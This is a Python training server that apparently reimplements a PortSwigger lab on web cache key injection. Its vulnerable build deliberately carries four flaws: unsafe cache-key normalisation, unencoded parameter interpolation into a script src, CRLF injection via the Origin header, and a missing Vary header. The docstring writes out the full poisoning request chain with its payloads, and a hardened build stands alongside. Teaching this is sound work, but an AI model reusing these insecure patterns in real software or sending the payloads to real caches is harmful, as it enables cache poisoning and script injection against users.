#!/usr/bin/env python3
"""
Lab: Cache key injection  (PortSwigger Web Security Academy — PRACTITIONER)

White-box reimplementation. stdlib only, raw asyncio HTTP/1.1, because the attack
needs byte-exact control over response headers.

FOUR INDEPENDENT BUGS
=====================

1. Flawed cache-key normalisation  ("cache key injection")
   The key is built by running the raw path+query through a regex that strips
   `utm_content`, then URL-DECODING the result and truncating it at the first
   `$$` sequence.  Consequences:

     * anything hidden after `$$` never reaches the key, yet is still parsed by
       the application  ->  an attacker can address the *same* cache entry with
       a *different* URL;
     * `?utm_content=...` is stripped from the key, so a second `?` can append
       arbitrary unkeyed parameters to any keyed URL:
           /login?lang=en?utm_content=z&cors=1&x=1
       normalises to `/login?lang=en&cors=1&x=1` (the `?utm_content=z` chunk is
       cut out), while the application still sees `cors=1` and `x=1`.

2. Client-side parameter pollution (CSPP)
   `/login/` interpolates `lang` into
       <script src='/js/localize.js?lang=<lang>&cors=0'></script>
   without URL-encoding it.  `&` and `#` inside `lang` therefore act as real
   delimiters, so the attacker chooses the parameters (and the fragment) of the
   localize.js request.

3. Response header injection
   `/js/localize.js?cors=1` URL-DECODES the `Origin` request header and reflects
   it verbatim into `Access-Control-Allow-Origin`.  A `%0d%0a` inside `Origin`
   therefore becomes a real CRLF: the attacker injects a second
   `Content-Length` plus an arbitrary response body.

4. Missing `Vary: Origin`
   The `Origin` header is never part of the key, so the CRLF-poisoned response
   is served to every later visitor that requests the same URL.

THE CHAIN
=========

  a) Poison the localize.js entry — the `$$` suffix is unkeyed (bug 1) and the
     injected Content-Length replaces the script body (bugs 3 and 4):

        GET /js/localize.js?lang=en&cors=1&x=1$$zz HTTP/1.1
        Origin: x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)

     key   -> /js/localize.js?lang=en&cors=1&x=1
     body  -> alert(1)

  b) Poison the home page — `utm_content` is unkeyed, so a request the victim
     never makes still fills the entry for `/` (bug 1).  The `lang` cookie
     supplies the redirect target, itself carrying the CSPP payload:

        GET /?utm_content=zz HTTP/1.1
        Cookie: lang=en%26cors=1%26x=1%24%24zz%23

     key     -> /
     response-> 302 Location: /login?lang=en%26cors=1%26x=1%24%24zz%23

  c) Victim visits `/`, follows the cached 302:

        /login?lang=en&cors=1&x=1$$zz#
          -> login page renders
             <script src='/js/localize.js?lang=en&cors=1&x=1$$zz#&cors=0'></script>
          -> browser requests /js/localize.js?lang=en&cors=1&x=1$$zz   (bug 2)
          -> key /js/localize.js?lang=en&cors=1&x=1  == poisoned key      -> HIT
          -> executes alert(1)

Ports:  LAB_PORT    (default 6900) — vulnerable build
        SECURE_PORT (default 6901) — hardened build (secure_server.py)
"""

import asyncio
import os
import re
import time
import urllib.parse

LAB_PORT = int(os.environ.get("LAB_PORT", "6900"))
SECURE = os.environ.get("SECURE", "0") == "1"
CACHE_TTL = 60

CACHE = {}                                    # effective key -> (stored_at, raw bytes)
STATS = {"hit": 0, "miss": 0, "bypass": 0}

# The flawed regex: it also matches a SECOND '?' , which is the whole trick.
UTM_RE = re.compile(r"[?&]utm_content=[^&]*")


# --------------------------------------------------------------------------- #
# cache
# --------------------------------------------------------------------------- #
def cache_key(path_and_query):
    """Effective cache key.

    VULNERABLE — strip utm_content (bug 1), URL-decode, truncate at `$$` (bug 1).
    SECURE     — keep the URL exactly as received; `$$`/utm have no meaning.
    """
    if SECURE:
        return path_and_query
    url = UTM_RE.sub("", path_and_query)
    url = urllib.parse.unquote(url)
    return url.split("$$", 1)[0]


def cache_get(key):
    """Return the stored raw response, rewritten to report a cache HIT."""
    entry = CACHE.get(key)
    if not entry:
        return None
    stored_at, raw = entry
    if time.time() - stored_at > CACHE_TTL:
        del CACHE[key]
        return None
    # Same byte length, so an injected Content-Length stays valid.
    return raw.replace(b"X-Cache: miss", b"X-Cache: hit", 1)


def cache_put(key, raw):
    CACHE[key] = (time.time(), raw)


def cacheable(path):
    return not path.startswith("/reset")


# --------------------------------------------------------------------------- #
# response building
# --------------------------------------------------------------------------- #
def build_response(status, headers, body, key_header=None, vary=None):
    if isinstance(body, str):
        body = body.encode()

    lines = ["HTTP/1.1 " + status]
    if key_header is not None:
        lines.append("X-Cache-Key: " + key_header)
    if vary:
        lines.append("Vary: " + vary)

    injected = None
    for k, v in headers.items():
        if "\r\n" in v:
            # Bug 3: raw CRLF smuggled through a reflected header value.
            injected = v
            lines.append("%s: %s" % (k, v.split("\r\n", 1)[0]))
            continue
        lines.append("%s: %s" % (k, v))

    if injected is not None:
        tail = injected.split("\r\n", 1)[1]
        # The smuggled headers replace ours entirely (that is the point).
        return ("\r\n".join(lines) + "\r\n" + tail).encode()

    if "Content-Length" not in headers:
        lines.append("Content-Length: %d" % len(body))
    return ("\r\n".join(lines) + "\r\n\r\n").encode() + body


LOGIN_FORM = """                    <h1>Login</h1>
                    <section>
                        <form class=login-form method=POST action="/login">
                            <input required type="hidden" name="csrf" value="G1UC2krntQjAAvKZJibtzsWhteI7ca18">
                            <label>Username</label>
                            <input required type=username name="username" autofocus>
                            <label>Password</label>
                            <input required type=password name="password">
                            <button class=button type=submit> Log in </button>
                        </form>
                    </section>"""


def login_page(raw_lang, host):
    """The CSPP sink.

    VULNERABLE: `lang` goes into the src attribute untouched (bug 2).
    SECURE:     fully URL-encoded, so `&`/`#`/`$` cannot act as delimiters.
    """
    if SECURE:
        src_lang = urllib.parse.quote(raw_lang, safe="")
    else:
        src_lang = raw_lang

    return """<!DOCTYPE html>
<html>
    <head>
        <link rel="canonical" href='//%s/login/'/>
        <title>Cache key injection</title>
    </head>
    <body>
        <div class=container>
            <header class=navigation-header>
                <a href=/>Home</a> <a href="/my-account">My account</a>
            </header>
            <script src='/js/localize.js?lang=%s&cors=0'></script>
%s
        </div>
    </body>
</html>""" % (host, src_lang, LOGIN_FORM)


# --------------------------------------------------------------------------- #
# routing
# --------------------------------------------------------------------------- #
def route(method, path, query, path_and_query, headers):
    qs = urllib.parse.parse_qs(query, keep_blank_values=True)
    cookies = {}
    for part in (headers.get("cookie") or "").split(";"):
        if "=" in part:
            k, v = part.strip().split("=", 1)
            cookies[k] = v

    def first(name, default=None):
        vals = qs.get(name)
        return vals[0] if vals else default

    origin = headers.get("origin")
    want_key = "x-get-cache-key" in (headers.get("pragma") or "").lower()
    key = cache_key(path_and_query)
    hit = cache_get(key) is not None
    xcache = "hit" if hit else "miss"

    key_header = None
    if want_key:
        key_header = key
        if origin is not None:
            key_header += "$$Origin=" + origin
        if not SECURE:
            key_header += "   [effective key: %r]" % key

    def serve(raw):
        return raw

    # ---- /reset ----------------------------------------------------------
    if path == "/reset":
        CACHE.clear()
        STATS["hit"] = STATS["miss"] = 0
        return build_response("200 OK",
                              {"Content-Type": "text/plain",
                               "Cache-Control": "no-store"}, b"cache cleared")

    # ---- /js/localize.js -------------------------------------------------
    if path == "/js/localize.js":
        lang = first("lang", "en")
        cors = first("cors", "0")

        if want_key:
            return build_response("200 OK", {"Content-Type": "text/plain"}, b"",
                                  key_header=key_header, vary="origin" if SECURE else None)

        cached = cache_get(key)
        if cached is not None:
            STATS["hit"] += 1
            return cached
        STATS["miss"] += 1

        hdrs = {"Content-Type": "application/javascript; charset=utf-8",
                "X-Cache": xcache,
                "Cache-Control": "max-age=%d" % CACHE_TTL}
        if SECURE:
            hdrs["Vary"] = "origin"

        if cors == "1" and origin is not None:
            if SECURE:
                # Never decode, never echo anything but a bare origin.
                if re.fullmatch(r"https?://[A-Za-z0-9.\-]+(:\d+)?", origin):
                    hdrs["Access-Control-Allow-Origin"] = origin
            else:
                # Bug 3: decoded Origin reflected verbatim.
                hdrs["Access-Control-Allow-Origin"] = urllib.parse.unquote(origin)

        js = "document.cookie = 'lang=%s';" % urllib.parse.quote(lang, safe="" if SECURE else " ")
        raw = build_response("200 OK", hdrs, js.encode())
        if cacheable(path):
            cache_put(key, raw)
        return raw

    # ---- /login ----------------------------------------------------------
    if path == "/login":
        # `lang` arrives already URL-decoded, so it may itself contain '&' and
        # '#' — that is exactly how the CSPP payload travels.  Re-encode it for
        # the Location header or the redirect target would be truncated.
        lang = urllib.parse.quote(first("lang", "en"), safe="")

        if want_key:
            return build_response("302 Found", {"Location": "/login/?lang=" + lang}, b"",
                                  key_header=key_header, vary="origin" if SECURE else None)

        cached = cache_get(key)
        if cached is not None:
            STATS["hit"] += 1
            return cached
        STATS["miss"] += 1
        raw = build_response("302 Found",
                             {"Location": "/login/?lang=" + lang,
                              "X-Cache": xcache,
                              "Cache-Control": "max-age=%d" % CACHE_TTL},
                             b"")
        if cacheable(path):
            cache_put(key, raw)
        return raw

    # ---- /login/ (CSPP sink) ---------------------------------------------
    if path in ("/login/", "/login/index.html"):
        raw_lang = first("lang", "en")
        host = headers.get("host", "localhost").split(":")[0]
        return build_response("200 OK",
                              {"Content-Type": "text/html; charset=utf-8",
                               "Cache-Control": "no-cache"}, login_page(raw_lang, host).encode())

    # ---- /my-account -----------------------------------------------------
    if path == "/my-account":
        return build_response("200 OK", {"Content-Type": "text/html; charset=utf-8"},
                              b"<html><body><h1>My Account</h1>"
                              b"<p>Logged in as wiener.</p></body></html>")

    # ---- / ---------------------------------------------------------------
    if path == "/":
        # The `lang` cookie carries the redirect target.  In the vulnerable
        # build it is used verbatim, so a value that is already percent-encoded
        # (`en%26cors=1...`) survives round-trip into the Location header and is
        # decoded once more by /login — one extra decode per hop, which is what
        # makes the CSPP payload reach the script src intact.
        lang = cookies.get("lang", "en")
        if SECURE:
            lang = urllib.parse.quote(lang, safe="")

        if want_key:
            return build_response("302 Found", {"Location": "/login?lang=" + lang}, b"",
                                  key_header=key_header, vary="origin" if SECURE else None)

        cached = cache_get(key)
        if cached is not None:
            STATS["hit"] += 1
            return cached
        STATS["miss"] += 1
        raw = build_response("302 Found",
                             {"Location": "/login?lang=" + lang,
                              "X-Cache": xcache,
                              "Cache-Control": "max-age=%d" % CACHE_TTL},
                             b"")
        if cacheable(path):
            cache_put(key, raw)
        return raw

    # ---- fallback --------------------------------------------------------
    return build_response("404 Not Found", {"Content-Type": "text/plain"}, b"Not Found",
                          key_header=key_header)


# --------------------------------------------------------------------------- #
# server
# --------------------------------------------------------------------------- #
async def handle(reader, writer):
    try:
        line = await reader.readline()
        if not line:
            return
        try:
            method, target, _version = line.decode("latin-1").split()
        except ValueError:
            writer.write(b"HTTP/1.1 400 Bad Request\r\nContent-Length: 0\r\n\r\n")
            await writer.drain()
            return

        headers = {}
        while True:
            h = await reader.readline()
            if h in (b"\r\n", b"\n", b""):
                break
            if b":" in h:
                k, v = h.decode("latin-1").split(":", 1)
                headers[k.strip().lower()] = v.strip()

        cl = headers.get("content-length", "")
        if cl.isdigit() and int(cl) > 0:
            await reader.readexactly(int(cl))

        split = urllib.parse.urlsplit(target)
        path = split.path
        query = split.query
        path_and_query = path + (("?" + query) if query else "")

        writer.write(route(method, path, query, path_and_query, headers))
        await writer.drain()
    except (ConnectionError, asyncio.IncompleteReadError):
        pass
    finally:
        try:
            writer.close()
        except Exception:
            pass


async def main():
    server = await asyncio.start_server(handle, "0.0.0.0", LAB_PORT, limit=1 << 20)
    print("[lab] cache-key-injection (%s) listening on :%d"
          % ("SECURE" if SECURE else "VULNERABLE", LAB_PORT), flush=True)
    async with server:
        await server.serve_forever()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
